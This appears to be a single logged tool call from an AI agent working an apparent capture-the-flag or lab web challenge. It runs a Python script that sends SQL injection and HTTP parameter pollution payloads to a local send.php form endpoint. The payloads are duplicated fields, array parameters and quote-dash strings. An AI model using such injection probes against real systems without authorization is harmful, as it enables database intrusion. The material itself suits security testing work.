# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\n# HTTP 参数污染 / 多值参数 —— send.php 可能有 filter_input 等只取最后一个的逻辑\n\ndef post_raw(body):\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return r.status, len(b)\n\nprint('dup fullname', post_raw('email=a%40b.com\u0026fullname=test\u0026fullname=test%27-- \u0026phone=123\u0026subject=t'))\nprint('fullname+subject inject', post_raw('email=a%40b.com\u0026fullname=test\u0026phone=123\u0026subject=t\\',123,123)'))\n# 数组参数\nprint('array param', post_raw('email=a%40b.com\u0026fullname[]=test%27\u0026phone=123\u0026subject=t'))\n# 全部为注入 payload\nprint('all inject', post_raw('email=%27-- \u0026fullname=%27-- \u0026phone=%27-- \u0026subject=%27-- '))\nPY"},"identifier":"hpp_and_array_tests"}
```

